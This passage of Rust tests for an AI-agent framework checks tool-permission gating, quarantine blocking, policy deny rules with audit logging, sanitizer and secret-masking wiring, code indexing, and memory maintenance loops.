            assert_matches!(
                decision,
                zeph_tools::AdversarialPolicyDecision::Error { .. }
            );
            assert_eq!(resolved_fail_open, fail_open);
            assert_eq!(calls, 0);
        }
    }

    #[tokio::test]
    async fn adversarial_gate_without_policies_allows_without_llm_call() {
        let file = tempfile::Builder::new()
            .prefix(".adversarial-policy-")
            .tempfile_in(".")
            .unwrap();
        std::fs::write(file.path(), "# only a comment\n\n").unwrap();
        let comment_only = file.path().to_string_lossy().into_owned();

        for policy_file in [Some(comment_only), None] {
            let (decision, _, calls) = decide_with_policy_file(policy_file, false).await;
            assert_matches!(decision, zeph_tools::AdversarialPolicyDecision::Allow);
            assert_eq!(calls, 0);
        }
    }

    #[tokio::test]
    async fn apply_summary_provider_none_returns_agent_unchanged() {
        let agent = make_agent();
        let result = apply_summary_provider(agent, None);
        drop(result);
    }

    #[tokio::test]
    async fn apply_summary_provider_some_attaches_provider() {
        let agent = make_agent();
        let sp = offline_provider();
        let result = apply_summary_provider(agent, Some(sp));
        drop(result);
    }

    #[tokio::test]
    async fn apply_response_cache_disabled_returns_agent_unchanged() {
        let tmp = tempfile::NamedTempFile::new().unwrap();
        let pool = file_pool(tmp.path()).await;
        let agent = make_agent();
        let cancel = tokio_util::sync::CancellationToken::new();
        let (result, handle) =
            apply_response_cache(agent, false, pool, 300, false, "embed-model".into(), cancel);
        assert!(
            handle.is_none(),
            "disabled cache must not spawn a background task"
        );
        drop(result);
    }

    #[tokio::test]
    async fn apply_response_cache_enabled_attaches_cache() {
        let tmp = tempfile::NamedTempFile::new().unwrap();
        let pool = file_pool(tmp.path()).await;
        let agent = make_agent();
        let cancel = tokio_util::sync::CancellationToken::new();
        let (result, handle) =
            apply_response_cache(agent, true, pool, 300, false, "embed-model".into(), cancel);
        assert!(handle.is_some(), "enabled cache must return a JoinHandle");
        drop(result);
        drop(handle);
    }

    #[tokio::test]
    async fn apply_response_cache_cleanup_spawns_without_panic() {
        let tmp = tempfile::NamedTempFile::new().unwrap();
        let pool = file_pool(tmp.path()).await;
        let agent = make_agent();
        let cancel = tokio_util::sync::CancellationToken::new();
        let child = cancel.child_token();

        let (_, cleanup_handle) =
            apply_response_cache(agent, true, pool, 300, false, "embed-model".into(), child);
        let cleanup_handle = cleanup_handle.expect("enabled cache must return a JoinHandle");

        cancel.cancel();

        tokio::time::timeout(std::time::Duration::from_secs(1), cleanup_handle)
            .await
            .expect("cleanup loop did not exit within 1 s after cancellation")
            .expect("cleanup loop panicked");
    }

    #[tokio::test]
    async fn apply_code_indexer_disabled_returns_no_runtime() {
        let full_config = Config {
            index: IndexConfig {
                enabled: false,
                ..IndexConfig::default()
            },
            ..Config::default()
        };
        let tmp = tempfile::NamedTempFile::new().unwrap();
        let pool = file_pool(tmp.path()).await;

        let (watcher, progress_rx) = apply_code_indexer(
            &full_config,
            None,
            offline_provider(),
            pool,
            false,
            None,
            None,
        )
        .await;
        assert!(watcher.is_none());
        assert!(progress_rx.is_none());
    }

    #[tokio::test]
    async fn apply_code_indexer_enabled_returns_runtime_without_watcher_when_disabled() {
        let full_config = Config {
            index: IndexConfig {
                enabled: true,
                watch: false,
                ..IndexConfig::default()
            },
            ..Config::default()
        };
        let tmp = tempfile::NamedTempFile::new().unwrap();
        let pool = file_pool(tmp.path()).await;
        let qdrant = QdrantOps::new("http://127.0.0.1:1", None).unwrap();

        let (watcher, _progress_rx) = apply_code_indexer(
            &full_config,
            Some(qdrant),
            offline_provider(),
            pool,
            false,
            None,
            None,
        )
        .await;
        assert!(watcher.is_none());
    }

    #[tokio::test]
    async fn apply_code_indexer_workspace_root_none_uses_current_dir() {
        let full_config = Config {
            index: IndexConfig {
                enabled: false,
                workspace_root: None,
                ..IndexConfig::default()
            },
            ..Config::default()
        };
        let tmp = tempfile::NamedTempFile::new().unwrap();
        let pool = file_pool(tmp.path()).await;

        let (watcher, _) = apply_code_indexer(
            &full_config,
            None,
            offline_provider(),
            pool,
            false,
            None,
            None,
        )
        .await;
        assert!(watcher.is_none());
    }

    #[tokio::test]
    async fn apply_code_indexer_workspace_root_some_path() {
        let tmp_dir = tempfile::tempdir().unwrap();
        let full_config = Config {
            index: IndexConfig {
                enabled: true,
                watch: false,
                workspace_root: Some(tmp_dir.path().to_path_buf()),
                ..IndexConfig::default()
            },
            ..Config::default()
        };
        let tmp_db = tempfile::NamedTempFile::new().unwrap();
        let pool = file_pool(tmp_db.path()).await;
        let qdrant = QdrantOps::new("http://127.0.0.1:1", None).unwrap();

        let (watcher, _) = apply_code_indexer(
            &full_config,
            Some(qdrant),
            offline_provider(),
            pool,
            false,
            None,
            None,
        )
        .await;
        assert!(watcher.is_none()); // watch = false
    }

    #[test]
    fn resolve_workspace_root_none_uses_current_dir() {
        let config = IndexConfig {
            workspace_root: None,
            ..IndexConfig::default()
        };
        assert_eq!(
            resolve_workspace_root(&config),
            std::env::current_dir().unwrap_or_default()
        );
    }

    #[test]
    fn resolve_workspace_root_some_path_is_used() {
        let tmp_dir = tempfile::tempdir().unwrap();
        let config = IndexConfig {
            workspace_root: Some(tmp_dir.path().to_path_buf()),
            ..IndexConfig::default()
        };
        assert_eq!(
            resolve_workspace_root(&config),
            tmp_dir.path().canonicalize().unwrap()
        );
    }

    /// `spawn_index_progress_status_forwarder` must forward each `IndexProgress` update as a
    /// human-readable status string, then send a completion message once `files_done` reaches
    /// `files_total`, clear the progress status and stop; completion is a one-shot notice
    /// that does not collapse. This is the mechanism
    /// that closes the "no status visibility during the initial index pass" gap (#5720 item D)
    /// for TUI/Telegram/Discord — previously only the CLI got a one-shot `eprintln!`.
    #[tokio::test]
    async fn spawn_index_progress_status_forwarder_forwards_progress_and_completes() {
        let (progress_tx, _keepalive) =
            tokio::sync::watch::channel(zeph_index::IndexProgress::default());
        let (status_tx, mut status_rx) =
            zeph_llm::status::status_channel(zeph_llm::status::StatusSource::Index);

        spawn_index_progress_status_forwarder(progress_tx.subscribe(), status_tx, None);

        let set = |text: &'static str| {
            zeph_llm::status::StatusUpdate::Set(zeph_llm::status::StatusText::new(text).unwrap())
        };

        progress_tx
            .send(zeph_index::IndexProgress {
                files_done: 1,
                files_total: 2,
                chunks_created: 3,
            })
            .unwrap();
        assert_eq!(
            status_rx.next().await.unwrap(),
            set("Indexing repository… (1/2 files)")
        );

        progress_tx
            .send(zeph_index::IndexProgress {
                files_done: 2,
                files_total: 2,
                chunks_created: 5,
            })
            .unwrap();
        // Completion is a one-shot notice and the progress status is cleared; the forwarder
        // then stops, which closes the channel and ends this drain loop.
        let mut notices = Vec::new();
        let mut last_update = None;
        while let Some(event) = status_rx.next_event().await {
            match event {
                zeph_llm::status::StatusEvent::Notice(text) => notices.push(text.into_string()),
                zeph_llm::status::StatusEvent::Update(update) => last_update = Some(update),
            }
        }
        assert_eq!(notices, ["Indexing complete"]);
        assert_eq!(last_update, Some(zeph_llm::status::StatusUpdate::Clear));
    }

    /// A zero-file project (`files_total == 0`) never sends any `IndexProgress` update from
    /// `index_project`'s batch loop (the `entries.chunks(..)` iterator is empty). In
    /// `spawn_background_indexer`, `progress_tx` is owned by the `fut` async block and is
    /// dropped once `index_project` returns and that block's scope ends — even having sent
    /// zero updates. This test reproduces that by dropping `progress_tx` directly: the
    /// forwarder's `progress_rx.changed()` must observe the closed channel and exit its loop
    /// cleanly, without hanging forever and without emitting a spurious completion/clear
    /// message for a project that had nothing to index.
    #[tokio::test]
    async fn spawn_index_progress_status_forwarder_exits_cleanly_for_zero_file_project() {
        let (progress_tx, _keepalive) =
            tokio::sync::watch::channel(zeph_index::IndexProgress::default());
        let (status_tx, mut status_rx) =
            zeph_llm::status::status_channel(zeph_llm::status::StatusSource::Index);

        spawn_index_progress_status_forwarder(progress_tx.subscribe(), status_tx, None);
        drop(progress_tx); // closes the watch channel, as if index_project finished with no updates

        assert!(
            status_rx.next().await.is_none(),
            "with zero updates ever sent, the forwarder must exit on channel closure without \
             emitting any status message"
        );
    }

    #[tokio::test]
    async fn apply_code_retrieval_with_disabled_index_returns_agent() {
        let agent = make_agent();
        let config = IndexConfig {
            enabled: false,
            ..IndexConfig::default()
        };
        let result = apply_code_retrieval(agent, &config);
        drop(result);
    }

    #[tokio::test]
    async fn apply_code_rag_retriever_disabled_is_noop() {
        let pool = memory_pool().await;
        let agent = make_agent();
        let config = IndexConfig {
            enabled: false,
            ..IndexConfig::default()
        };
        let result = apply_code_rag_retriever(agent, &config, None, offline_provider(), pool);
        assert!(
            !result.has_code_retriever(),
            "disabled index must leave retriever None"
        );
    }

    #[tokio::test]
    async fn apply_code_rag_retriever_no_qdrant_is_noop() {
        let pool = memory_pool().await;
        let agent = make_agent();
        let config = IndexConfig {
            enabled: true,
            budget_ratio: 0.4,
            ..IndexConfig::default()
        };
        let result = apply_code_rag_retriever(agent, &config, None, offline_provider(), pool);
        assert!(
            !result.has_code_retriever(),
            "missing qdrant ops must leave retriever None"
        );
    }

    #[tokio::test]
    async fn apply_code_rag_retriever_mcp_enabled_is_noop() {
        let pool = memory_pool().await;
        let agent = make_agent();
        let config = IndexConfig {
            enabled: true,
            mcp_enabled: true,
            budget_ratio: 0.4,
            ..IndexConfig::default()
        };
        let qdrant = QdrantOps::new("http://127.0.0.1:1", None).unwrap();
        let result =
            apply_code_rag_retriever(agent, &config, Some(qdrant), offline_provider(), pool);
        assert!(
            !result.has_code_retriever(),
            "mcp_enabled must leave retriever None"
        );
    }

    // --- apply_nli_sanitizer_with_cfg (#5438) ---

    #[tokio::test]
    async fn apply_nli_sanitizer_disabled_does_not_set_metrics_flag() {
        let (tx, rx) = tokio::sync::watch::channel(zeph_core::metrics::MetricsSnapshot::default());
        let agent = make_agent().with_metrics(tx);
        let nli_config = zeph_sanitizer::nli::NliConfig {
            enabled: false,
            ..zeph_sanitizer::nli::NliConfig::default()
        };
        let result =
            apply_nli_sanitizer_with_cfg(agent, offline_provider(), None, &nli_config, None);
        drop(result);
        assert!(
            !rx.borrow().nli_enabled,
            "disabled config must not attach the NLI sanitizer"
        );
    }

    #[tokio::test]
    async fn apply_nli_sanitizer_enabled_attaches_and_sets_metrics_flag() {
        let (tx, rx) = tokio::sync::watch::channel(zeph_core::metrics::MetricsSnapshot::default());
        let agent = make_agent().with_metrics(tx);
        let nli_config = zeph_sanitizer::nli::NliConfig {
            enabled: true,
            ..zeph_sanitizer::nli::NliConfig::default()
        };
        let result =
            apply_nli_sanitizer_with_cfg(agent, offline_provider(), None, &nli_config, None);
        drop(result);
        assert!(
            rx.borrow().nli_enabled,
            "enabled config must attach the NLI sanitizer and flip the metrics flag"
        );
    }

    // --- apply_secret_masking (#5437) ---

    #[tokio::test]
    async fn apply_secret_masking_none_does_not_set_metrics_flag() {
        let (tx, rx) = tokio::sync::watch::channel(zeph_core::metrics::MetricsSnapshot::default());
        let agent = make_agent().with_metrics(tx);
        let result = apply_secret_masking(agent, None);
        drop(result);
        assert!(
            !rx.borrow().secret_masking_enabled,
            "None registry must not attach secret masking"
        );
    }

    #[tokio::test]
    async fn apply_secret_masking_some_attaches_and_sets_metrics_flag() {
        let (tx, rx) = tokio::sync::watch::channel(zeph_core::metrics::MetricsSnapshot::default());
        let agent = make_agent().with_metrics(tx);
        let registry = std::sync::Arc::new(zeph_sanitizer::secret_mask::SecretMaskRegistry::new());
        let result = apply_secret_masking(agent, Some(registry));
        drop(result);
        assert!(
            rx.borrow().secret_masking_enabled,
            "Some(registry) must attach secret masking and flip the metrics flag"
        );
    }

    // --- apply_debug_dumper (#5649) ---

    /// Regression test for #5649: when `DebugDumper::new` fails (e.g. the configured directory
    /// path is actually a file), `apply_debug_dumper` must fall back to the agent unchanged and
    /// return the original `dir` rather than propagating the error or wiring a half-initialized
    /// dumper.
    #[tokio::test]
    async fn apply_debug_dumper_new_failure_returns_agent_and_dir_unchanged() {
        let agent = make_agent();
        let tmp = tempfile::NamedTempFile::new().unwrap();
        // `DebugDumper::new` joins a timestamp segment onto `dir` and calls
        // `create_dir_all` on it; since `tmp.path()` is a file, not a directory,
        // that create_dir_all call fails, forcing the Err branch.
        let dir = tmp.path().to_owned();
        let (result_agent, result_dir) =
            apply_debug_dumper(agent, &dir, zeph_core::debug_dump::DumpFormat::Raw, false);
        assert_eq!(
            result_dir, dir,
            "on DebugDumper::new failure, the original dir must be returned unchanged"
        );
        assert!(
            !result_agent.has_debug_dumper(),
            "on DebugDumper::new failure, no debug dumper must be wired onto the agent"
        );
    }

    // --- apply_common_tool_gating / register_mcp_tool_ids (#5611) ---

    /// Mock executor that only handles calls matching its own `tool_id`, mirroring
    /// `CompositeExecutor`'s first-match-wins dispatch (`Ok(None)` = "not mine, try next").
    #[derive(Debug)]
    struct TaggedMock(String);

    impl ToolExecutor for TaggedMock {
        fn execute(
            &self,
            _response: &str,
        ) -> impl std::future::Future<Output = Result<Option<ToolOutput>, ToolError>> + Send
        {
            std::future::ready(Ok(None))
        }

        fn execute_tool_call(
            &self,
            call: &zeph_tools::ToolCall,
        ) -> impl std::future::Future<Output = Result<Option<ToolOutput>, ToolError>> + Send
        {
            if call.tool_id != self.0 {
                return std::future::ready(Ok(None));
            }
            std::future::ready(Ok(Some(ToolOutput {
                tool_name: call.tool_id.clone(),
                summary: "ok".into(),
                blocks_executed: 1,
                filter_stats: None,
                diff: None,
                streamed: false,
                terminal_id: None,
                locations: None,
                raw_response: None,
                claim_source: None,
                ..Default::default()
            })))
        }
        zeph_tools::tool_executor_no_inner_defaults!();
    }

    fn make_tool_call(tool_id: &str) -> zeph_tools::ToolCall {
        zeph_tools::ToolCall {
            tool_id: tool_id.into(),
            params: serde_json::Map::new(),
            attribution: zeph_tools::CallAttribution::default(),
            context: None,
            tool_call_id: None,
        }
    }

    fn make_test_mcp_tool(server_id: &str, name: &str) -> zeph_mcp::McpTool {
        zeph_mcp::McpTool {
            server_id: server_id.into(),
            name: name.to_owned(),
            description: String::new(),
            input_schema: serde_json::Value::Null,
            output_schema: None,
            security_meta: zeph_mcp::tool::ToolSecurityMeta::default(),
        }
    }

    /// Regression test for #5611: the gate must wrap the ENTIRE composed tree — including
    /// tools that used to be composed outside it in ACP/daemon (memory, MCP) — not just the
    /// base chain. Mirrors the production shape built by `spawn_acp_agent`/`run_daemon`:
    /// a "memory_save"-like tool and an MCP-sourced tool sit alongside a readonly tool in one
    /// `CompositeExecutor` tree, gated by a single outermost `apply_common_tool_gating` call.
    #[tokio::test]
    async fn quarantine_blocks_memory_and_mcp_tools_reached_through_composed_tree() {
        let mcp_tool = make_test_mcp_tool("fs", "write_file");
        let mcp_tool_id = mcp_tool.sanitized_id();

        let inner: Arc<dyn zeph_tools::ErasedToolExecutor> =
            Arc::new(zeph_tools::CompositeExecutor::new(
                TaggedMock("memory_save".to_owned()),
                zeph_tools::CompositeExecutor::new(
                    TaggedMock(mcp_tool_id.clone()),
                    TaggedMock("read".to_owned()),
                ),
            ));
        let gated = apply_common_tool_gating(
            zeph_tools::DynExecutor(inner),
            &zeph_tools::PermissionPolicy::default(),
            zeph_common::TurnTrustFloor::default(),
            mcp_ids_handle_for(std::slice::from_ref(&mcp_tool)),
        );
        gated.set_effective_trust(zeph_common::SkillTrustLevel::Quarantined);

        let memory_result = gated
            .execute_tool_call(&make_tool_call("memory_save"))
            .await;
        assert_matches!(
            memory_result,
            Err(zeph_tools::ToolError::Blocked { .. }),
            "memory_save must be denied under Quarantine even when composed outside the \
             former gate boundary, got {memory_result:?}"
        );

        let mcp_result = gated.execute_tool_call(&make_tool_call(&mcp_tool_id)).await;
        assert_matches!(
            mcp_result,
            Err(zeph_tools::ToolError::Blocked { .. }),
            "MCP-sourced tool must be denied under Quarantine once its id is registered, \
             got {mcp_result:?}"
        );

        let read_result = gated.execute_tool_call(&make_tool_call("read")).await;
        assert!(
            read_result.is_ok(),
            "readonly native tool must remain reachable under Quarantine, got {read_result:?}"
        );
    }

    /// Companion to the above: under `Trusted`, none of the gate's Quarantine-specific
    /// denials apply, so all three tools in the same composed tree must dispatch normally.
    #[tokio::test]
    async fn trusted_allows_memory_and_mcp_tools_through_composed_tree() {
        let mcp_tool = make_test_mcp_tool("fs", "write_file");
        let mcp_tool_id = mcp_tool.sanitized_id();

        let inner: Arc<dyn zeph_tools::ErasedToolExecutor> =
            Arc::new(zeph_tools::CompositeExecutor::new(
                TaggedMock("memory_save".to_owned()),
                zeph_tools::CompositeExecutor::new(
                    TaggedMock(mcp_tool_id.clone()),
                    TaggedMock("read".to_owned()),
                ),
            ));
        let policy =
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full);
        let gated = apply_common_tool_gating(
            zeph_tools::DynExecutor(inner),
            &policy,
            zeph_common::TurnTrustFloor::default(),
            mcp_ids_handle_for(std::slice::from_ref(&mcp_tool)),
        );
        gated.set_effective_trust(zeph_common::SkillTrustLevel::Trusted);

        for tool_id in ["memory_save", mcp_tool_id.as_str(), "read"] {
            let result = gated.execute_tool_call(&make_tool_call(tool_id)).await;
            assert!(
                result.is_ok(),
                "{tool_id} must dispatch normally under Trusted/Full autonomy, got {result:?}"
            );
        }
    }

    /// #5886: with declarative policy and adversarial policy both disabled (the default
    /// `Config`), `build_policy_gate_pieces` must produce all-`None` pieces — no enforcer
    /// compiled, no adversarial validator/client built, matching the pre-extraction behavior
    /// at all three original call sites when their respective config sections are off.
    #[tokio::test]
    async fn build_policy_gate_pieces_disabled_config_yields_all_none() {
        let config = Config::default();
        let pieces = build_policy_gate_pieces(
            &config,
            &offline_provider(),
            &zeph_core::UsageQueue::default(),
        )
        .await;
        assert!(pieces.policy_enforcer.is_none());
        assert!(pieces.adversarial_validator.is_none());
        assert!(pieces.adversarial_llm_client.is_none());
        assert!(pieces.adv_policy_info.is_none());
    }

    /// #5886: `[tools.policy] enabled = true` with a valid rule set must compile a
    /// `PolicyEnforcer` — proves `build_policy_gate_pieces` reaches the compile step and
    /// preserves the merge with `[tools.authorization]` (empty here, so it's a no-op merge).
    #[tokio::test]
    async fn build_policy_gate_pieces_compiles_enforcer_when_policy_enabled() {
        let mut config = Config::default();
        config.tools.policy = zeph_tools::PolicyConfig {
            enabled: true,
            default_effect: zeph_tools::DefaultEffect::Allow,
            rules: vec![zeph_tools::PolicyRuleConfig {
                effect: zeph_tools::PolicyEffect::Deny,
                tool: "shell".into(),
                paths: vec![],
                env: vec![],
                trust_level: None,
                args_match: None,
                capabilities: vec![],
            }],
            ..Default::default()
        };
        let pieces = build_policy_gate_pieces(
            &config,
            &offline_provider(),
            &zeph_core::UsageQueue::default(),
        )
        .await;
        assert!(
            pieces.policy_enforcer.is_some(),
            "a valid enabled policy config must compile to Some(enforcer)"
        );
    }

    /// #5886: with `PolicyGatePieces::default()` (all `None`), `apply_policy_gate_chain` must be
    /// a pure pass-through — neither gate constructed — so a call reaches the trust-gated inner
    /// executor unchanged. This is the state serve's pre-fix test fixtures (and any future
    /// fixture that doesn't configure policy/adversarial) rely on.
    #[tokio::test]
    async fn apply_policy_gate_chain_with_default_pieces_is_pass_through() {
        let inner: Arc<dyn zeph_tools::ErasedToolExecutor> = Arc::new(NoopExec);
        let policy =
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full);
        let trust_gated = apply_common_tool_gating(
            zeph_tools::DynExecutor(inner),
            &policy,
            zeph_common::TurnTrustFloor::default(),
            mcp_ids_handle_for(&[]),
        );
        let executor = apply_policy_gate_chain(
            trust_gated,
            &PolicyGatePieces::default(),
            None,
            None,
            &mcp_ids_handle_for(&[]),
        );
        let result = executor.execute_tool_call(&make_tool_call("read")).await;
        assert!(
            result.is_ok(),
            "default (all-None) PolicyGatePieces must not block any call, got {result:?}"
        );
    }

    /// #5886/#5973 regression: `apply_policy_gate_chain` must wrap the trust-gated executor in
    /// a real `PolicyGateExecutor` when `pieces.policy_enforcer` is `Some`, and a deny rule must
    /// still block the call — this is the exact guardrail that pins the serve wiring fix (the
    /// pre-fix `serve/deps.rs::build_tool_executor` never called this function at all).
    ///
    /// #6565 regression: `apply_policy_gate_chain` must also forward `audit_logger` into the
    /// declarative `PolicyGateExecutor` branch (it was previously only wired into the
    /// adversarial branch), so both the deny and the allow decision land in the audit log.
    #[tokio::test]
    async fn apply_policy_gate_chain_blocks_denied_tool_when_policy_enforcer_present() {
        let policy_config = zeph_tools::PolicyConfig {
            enabled: true,
            default_effect: zeph_tools::DefaultEffect::Allow,
            rules: vec![zeph_tools::PolicyRuleConfig {
                effect: zeph_tools::PolicyEffect::Deny,
                tool: "shell".into(),
                paths: vec![],
                env: vec![],
                trust_level: None,
                args_match: None,
                capabilities: vec![],
            }],
            ..Default::default()
        };
        let enforcer =
            std::sync::Arc::new(zeph_tools::PolicyEnforcer::compile(&policy_config).unwrap());
        let pieces = PolicyGatePieces {
            policy_enforcer: Some(enforcer),
            adversarial_validator: None,
            adversarial_llm_client: None,
            adv_policy_info: None,
            policy_configured: true,
        };

        let dir = tempfile::tempdir().unwrap();
        let log_path = dir.path().join("audit.log");
        let audit_config = zeph_tools::AuditConfig {
            enabled: true,
            destination: zeph_tools::AuditDestination::File(log_path.clone()),
            ..Default::default()
        };
        let audit_logger = Arc::new(
            zeph_tools::AuditLogger::from_config(&audit_config, false)
                .await
                .unwrap(),
        );

        let inner: Arc<dyn zeph_tools::ErasedToolExecutor> = Arc::new(NoopExec);
        let policy =
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full);
        let trust_gated = apply_common_tool_gating(
            zeph_tools::DynExecutor(inner),
            &policy,
            zeph_common::TurnTrustFloor::default(),
            mcp_ids_handle_for(&[]),
        );
        let executor = apply_policy_gate_chain(
            trust_gated,
            &pieces,
            Some(&audit_logger),
            None,
            &mcp_ids_handle_for(&[]),
        );

        let result = executor.execute_tool_call(&make_tool_call("shell")).await;
        assert_matches!(
            result,
            Err(zeph_tools::ToolError::Blocked { .. }),
            "expected apply_policy_gate_chain to block a denied tool call through the full \
             trust+policy wrap, got {result:?}"
        );

        let allow_result = executor.execute_tool_call(&make_tool_call("read")).await;
        assert!(
            allow_result.is_ok(),
            "expected an unmatched tool to fall through to the default Allow effect, got \
             {allow_result:?}"
        );

        let content = tokio::fs::read_to_string(&log_path).await.unwrap();
        assert!(
            content.contains("\"type\":\"blocked\"")
                && content.contains("\"error_category\":\"policy_blocked\""),
            "declarative PolicyGateExecutor deny decision must be recorded in the audit log \
             (#6565), got: {content}"
        );
        assert!(
            content.contains("\"type\":\"allowed\""),
            "declarative PolicyGateExecutor allow decision must also be recorded in the audit \
             log, got: {content}"
        );
    }

    async fn make_test_memory(
        provider: AnyProvider,
    ) -> std::sync::Arc<zeph_memory::semantic::SemanticMemory> {
        std::sync::Arc::new(
            zeph_memory::semantic::SemanticMemory::new(
                ":memory:",
                "http://127.0.0.1:1",
                None,
                provider,
                "test-model",
            )
            .await
            .unwrap(),
        )
    }

    /// #6180 regression: `skip_eviction=true` (the `runner.rs` `--bare` case) must omit only
    /// `mem-eviction` — the other nine loops (five unconditional/config-gated, plus the four
    /// #5979 loops enabled below) must still register. Closes a coverage gap flagged in review:
    /// `skip_eviction`/`status_tx` are the two parameters that justified extracting a shared
    /// function in the first place, yet no test exercised a non-default value for either.
    #[tokio::test]
    async fn spawn_memory_maintenance_loops_skip_eviction_omits_only_eviction() {
        let mut config = Config::default();
        config.memory.compression_guidelines.enabled = true;
        config.memory.tree.enabled = true;
        config.memory.hebbian.enabled = true;
        config.memory.episodic_consolidation.enabled = true;
        config.memory.optical_forgetting.enabled = true;
        let app = crate::bootstrap::AppBuilder::for_test(config);
        let provider = AnyProvider::Mock(zeph_llm::mock::MockProvider::default());
        let memory = make_test_memory(provider.clone()).await;
        let cancel = tokio_util::sync::CancellationToken::new();
        let supervisor = zeph_common::TaskSupervisor::new(cancel);

        spawn_memory_maintenance_loops(&app, &memory, &provider, &supervisor, None, true, "test");

        let names: std::collections::HashSet<String> = supervisor
            .snapshot()
            .into_iter()
            .map(|s| s.name.to_string())
            .collect();
        assert!(
            !names.contains("mem-eviction"),
            "skip_eviction=true must omit mem-eviction, got {names:?}"
        );
        for expected in [
            "mem-tier-promotion",
            "mem-scene-consolidation",
            "mem-consolidation",
            "mem-forgetting",
            "mem-guidelines",
            "mem-tree-consolidation",
            "mem-hebbian-consolidation",
            "mem-episodic-consolidation",
            "mem-optical-forgetting",
        ] {
            assert!(
                names.contains(expected),
                "skip_eviction=true must not affect the other loops; expected {expected}, got \
                 {names:?}"
            );
        }
    }

    /// #6180 regression: `status_tx = Some(...)` (the `runner.rs`/`daemon.rs` case) must not
    /// prevent the hebbian-consolidation loop from registering — `status_tx` only threads through
    /// to the loop's runtime status messages, not its registration on the supervisor.
    #[tokio::test]
    async fn spawn_memory_maintenance_loops_with_status_tx_registers_hebbian_loop() {
        let mut config = Config::default();
        config.memory.hebbian.enabled = true;
        let app = crate::bootstrap::AppBuilder::for_test(config);
        let provider = AnyProvider::Mock(zeph_llm::mock::MockProvider::default());
        let memory = make_test_memory(provider.clone()).await;
        let cancel = tokio_util::sync::CancellationToken::new();
        let supervisor = zeph_common::TaskSupervisor::new(cancel);
        let (status_tx, _status_rx) =
            zeph_llm::status::status_channel(zeph_llm::status::StatusSource::Agent);

        spawn_memory_maintenance_loops(
            &app,
            &memory,
            &provider,
            &supervisor,
            Some(&status_tx),
            false,
            "test",
        );

        let names: std::collections::HashSet<String> = supervisor
            .snapshot()
            .into_iter()
            .map(|s| s.name.to_string())
            .collect();
        assert!(
            names.contains("mem-hebbian-consolidation"),
            "status_tx=Some(...) must still register the hebbian-consolidation loop, got \
             {names:?}"
        );
    }

    // --- #6578/#6579/#6574/#6581 entry-point security wiring regressions ---
    //
    // `Agent::services` (where `risk_chain_accumulator`/`mage_accumulator`/`typed_pages_state`
    // actually live) is `pub(crate)` to `zeph-core`, not visible from this binary crate, so
    // these tests cannot assert "the Agent now contains X" directly the way zeph-core's own
    // `agent/tests/mage_signal_mapping_tests.rs` does. Instead they prove wiring via `Arc`
    // strong-count (`wire_risk_chain`/`apply_security_pipeline` must retain a live clone of
    // each `Arc`-backed field, not merely construct-and-discard it — the exact failure mode of
    // the original bug: `ShellExecutor.risk_chain`/`AgentBuilder`'s security services silently
    // staying `None`/noop when a call site is missing) and, for non-`Arc` fields,
    // `Agent::security_wiring_snapshot()`. Full integration coverage across daemon/acp/serve is
    // impractical here (heavy bootstrap); the architectural defense is that all 4 entry points
    // now call the same `apply_security_pipeline`/`wire_risk_chain` functions tested below, so a
    // future dropped call site is a one-line diff against a shared, tested helper rather than a
    // silently-incomplete duplicated wiring block.

    /// #6578: `wire_risk_chain` must hand `ShellExecutor::with_risk_chain` a live clone of the
    /// `Arc` it returns to the caller — a strong count that never rises above 1 would mean the
    /// executor never actually retained the accumulator, reproducing the original defect where
    /// `ShellExecutor.risk_chain` stayed `None` and the multi-step attack-chain check
    /// (`SensitiveRead` -> `NetworkEgress`) was silently skipped.
    #[test]
    fn wire_risk_chain_attaches_the_returned_accumulator_to_the_executor() {
        let shell_executor = zeph_tools::ShellExecutor::new(&zeph_tools::ShellConfig::default());
        let queue: zeph_tools::RiskSignalQueue = Arc::new(parking_lot::Mutex::new(Vec::new()));
        let (shell_executor, accumulator) = wire_risk_chain(
            shell_executor,
            queue,
            &zeph_config::tools::ShellConfig::default(),
        );
        assert_eq!(
            Arc::strong_count(&accumulator),
            2,
            "ShellExecutor::with_risk_chain must retain a clone of the accumulator it was \
             given, not just construct-and-discard it"
        );
        drop(shell_executor);
        assert_eq!(
            Arc::strong_count(&accumulator),
            1,
            "dropping the wired ShellExecutor must release its clone of the accumulator"
        );
    }

    /// #6581: structural guardrail — none of the 12 security-relevant `AgentBuilder` setters
    /// consolidated by `apply_security_pipeline` may be called inline (bypassing the pipeline)
    /// from any of the four agent entry points. A future entry point (or a regression in an
    /// existing one) that reaches for e.g. `.with_shadow_sentinel(...)` directly, instead of
    /// going through `apply_security_pipeline`, defeats the single-call-site guarantee this
    /// consolidation establishes.
    ///
    /// `with_signal_queue`, `with_enforcement_mode`, and `with_scan_user_input` are
    /// intentionally excluded from `SETTER_NAMES` — those method names are also defined on
    /// `ScopedToolExecutor`/`PolicyGateExecutor`/`ContentSanitizer` (multi-receiver), so a
    /// name-only scan would false-positive on those legitimate non-`Agent` call sites (e.g.
    /// `scoped.with_signal_queue(...)`). Covered instead by the behavioral snapshot test below.
    ///
    /// KNOWN LIMITATION: this proves the four entry points don't inline these setters; it does
    /// NOT prove an entry point actually calls `apply_security_pipeline` with populated
    /// (non-default/non-`None`) inputs — an entry point could theoretically call the pipeline
    /// with an empty/default `SecurityWiringInputs` and still pass this test while wiring
    /// nothing. This mirrors the project's `tokio::spawn` awk-scan "known limitation"
    /// convention (`.claude/rules/continuous-improvement.md`) and is an accepted, documented
    /// limitation, not a defect to fix here.
    #[test]
    fn entry_points_never_inline_security_setters() {
        const SETTER_NAMES: &[&str] = &[
            "with_risk_chain_accumulator",
            "with_mage_accumulator_config",
            "with_typed_pages_state",
            "with_shadow_sentinel",
            "with_vigil_config",
            "with_hooks_config",
            "with_mcp_tool_list",
            "with_trajectory_risk_slot",
            "with_trajectory_config",
            "with_memory_consent_trust_slot",
            "with_llm_classifier",
            "with_injection_classifier",
        ];
        let entry_points: &[&str] = &[
            concat!(env!("CARGO_MANIFEST_DIR"), "/src/runner.rs"),
            concat!(env!("CARGO_MANIFEST_DIR"), "/src/daemon.rs"),
            concat!(env!("CARGO_MANIFEST_DIR"), "/src/acp.rs"),
            concat!(env!("CARGO_MANIFEST_DIR"), "/src/serve/agent_factory.rs"),
        ];

        let mut violations = Vec::new();
        for path in entry_points {
            let content = std::fs::read_to_string(path)
                .unwrap_or_else(|e| panic!("failed to read {path}: {e}"));
